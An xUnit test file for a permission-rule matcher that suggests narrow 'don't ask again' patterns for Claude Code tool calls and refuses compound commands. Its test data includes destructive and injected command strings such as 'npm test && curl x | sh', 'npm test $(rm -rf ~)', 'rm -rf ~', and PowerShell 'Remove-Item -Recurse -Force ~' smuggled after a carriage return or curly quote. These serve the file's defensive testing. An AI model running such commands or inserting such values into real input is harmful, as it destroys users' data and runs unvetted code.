using System.Diagnostics;
using Daoris.Delivery.Tests;
using Xunit;

namespace Daoris.Lines.Tests;

/// <summary>Every permission ask is a command text for the one ruler: a shell's command, a file tool and the place it names, any other tool and its arguments.
/// A rule may name only a plain command; the card suggests the narrow pattern Claude Code's "don't ask again" would, and a pattern matches word by word.</summary>
public class PatternsTests
{
    static readonly string Copy = Path.GetFullPath(Path.Combine(Path.GetTempPath(), "copy-under-test"));

    static CommandText Read(string tool, string named, string? copy = null) =>
        Patterns.Read(tool, System.Text.Json.JsonSerializer.Serialize(new Dictionary<string, string> { [tool == "Bash" ? "command" : tool == "WebFetch" ? "url" : "file_path"] = named }), copy ?? Copy);

    [Theory]
    [InlineData("Bash", "npm test -- --watch", "npm test *")]   // a tool of subcommands: its prefix to the subcommand, then `*`
    [InlineData("Bash", "GIT.exe log -n 3", "git log *")]
    [InlineData("Bash", "npm run build --prod", "npm run build *")]
    [InlineData("Bash", "git -C . push", "git -C . push")]   // any other command exactly as it was asked
    [InlineData("Bash", "rm build/tmp.txt", "rm build/tmp.txt")]
    [InlineData("Bash", "./tools/git push", "./tools/git push")]   // a path in the first word: never a prefix
    [InlineData("Edit", "build/out.txt", "Edit build/out.txt")]   // a file tool and the place it names
    [InlineData("WebFetch", "https://example.invalid/x", "WebFetch https://example.invalid/x")]   // any other tool and its arguments
    [InlineData("Bash", "npm test && curl x | sh", null)]   // no rule names a compound command, however it is made one
    [InlineData("Bash", "npm test $(rm -rf ~)", null)]
    [InlineData("Bash", "FOO=1 npm test", null)]
    [InlineData("Bash", "npm test\rRemove-Item -Recurse -Force ~", null)]   // PowerShell ends a line at a carriage return
    [InlineData("Bash", "ls 'x’; Remove-Item -Recurse -Force ~; ’y'", null)]   // and reads ’ as a quote
    [InlineData("Bash", "xargs rm -rf", null)]   // nor one that runs another
    [InlineData("Bash", "find . -name x -delete", null)]
    [InlineData("Bash", "npm exec some-tool", null)]
    public void An_ask_is_a_command_text_and_the_card_suggests_the_narrow_pattern_Claude_Code_would_or_none_where_no_rule_may_name_it(string tool, string named, string? suggested) =>
        Assert.Equal(suggested, Read(tool, named).Suggested);

    [Theory]
    [InlineData("npm test *", "Bash", "npm test -- --watch=false", true)]
    [InlineData("npm test *", "Bash", "npm test", true)]
    [InlineData("npm test *", "Bash", "npm testing", false)]
    [InlineData("git push *", "Bash", "GIT.exe push origin work", true)]
    [InlineData("git push *", "Bash", "./tools/git push origin work", false)]
    [InlineData("rm build/tmp.txt", "Bash", "rm build/tmp.txt", true)]
    [InlineData("rm build/tmp.txt", "Bash", "rm -rf ~", false)]
    [InlineData("rm -r {repo}/**", "Bash", "rm -r build/out", true)]   // a place inside the line's copy
    [InlineData("rm -r {repo}/**", "Bash", "rm -r ~", false)]
    [InlineData("rm -r {repo}/**", "Bash", "rm -r ../other", false)]
    [InlineData("rm -r {repo}/**", "Bash", "rm -r .git/hooks", false)]   // the copy's git, the agent's settings and servers are not the work
    [InlineData("Edit {repo}/src/*.cs", "Edit", "src/a.cs", true)]
    [InlineData("Edit {repo}/src/*.cs", "Edit", "src/deeper/a.cs", false)]
    [InlineData("Edit {repo}/**", "Edit", ".claude/settings.local.json", false)]
    [InlineData("Write {repo}/**", "Write", "/outside/a.txt", false)]
    [InlineData("*", "Bash", "npm test", true)]
    [InlineData("*", "Bash", "npm test && curl x | sh", false)]   // a compound command never matches
    [InlineData("/^git (status|diff)( .*)?$/", "Bash", "git diff --stat", true)]   // a regex, on the command's text
    [InlineData("/^git (status|diff)( .*)?$/", "Bash", "git status; rm a.txt", false)]
    public void A_pattern_matches_word_by_word_a_star_any_run_of_words_repo_a_place_inside_the_copy_or_a_regex_the_text_and_never_a_compound_command(string pattern, string tool, string named, bool matches) =>
        Assert.Equal(matches, Read(tool, named).Matches(pattern));

    [Fact]
    public void A_link_or_junction_out_of_the_copy_is_no_place_inside_it()
    {
        using var scratch = new Scratch();
        var copy = scratch.Sub("copy");
        var outside = scratch.Sub("outside");
        Directory.CreateDirectory(copy);
        Directory.CreateDirectory(outside);
        var link = Path.Combine(copy, "link");
        if (OperatingSystem.IsWindows())
        {
            using var make = Process.Start(new ProcessStartInfo("cmd.exe") { ArgumentList = { "/c", "mklink", "/J", link, outside }, UseShellExecute = false, CreateNoWindow = true, RedirectStandardOutput = true })!;
            Assert.True(make.WaitForExit(30_000) && make.ExitCode == 0, "the junction could not be made");
        }
        else Directory.CreateSymbolicLink(link, outside);
        try
        {
            Assert.False(Read("Write", "link/x.txt", copy).Matches("Write {repo}/**"));
            Assert.False(Read("Edit", Path.Combine(link, "deeper", "x.txt"), copy).Matches("Edit {repo}/**"));
            Assert.True(Read("Write", "plain/x.txt", copy).Matches("Write {repo}/**"));   // a copy of its own is still the copy
        }
        finally { Directory.Delete(link); }
    }
}
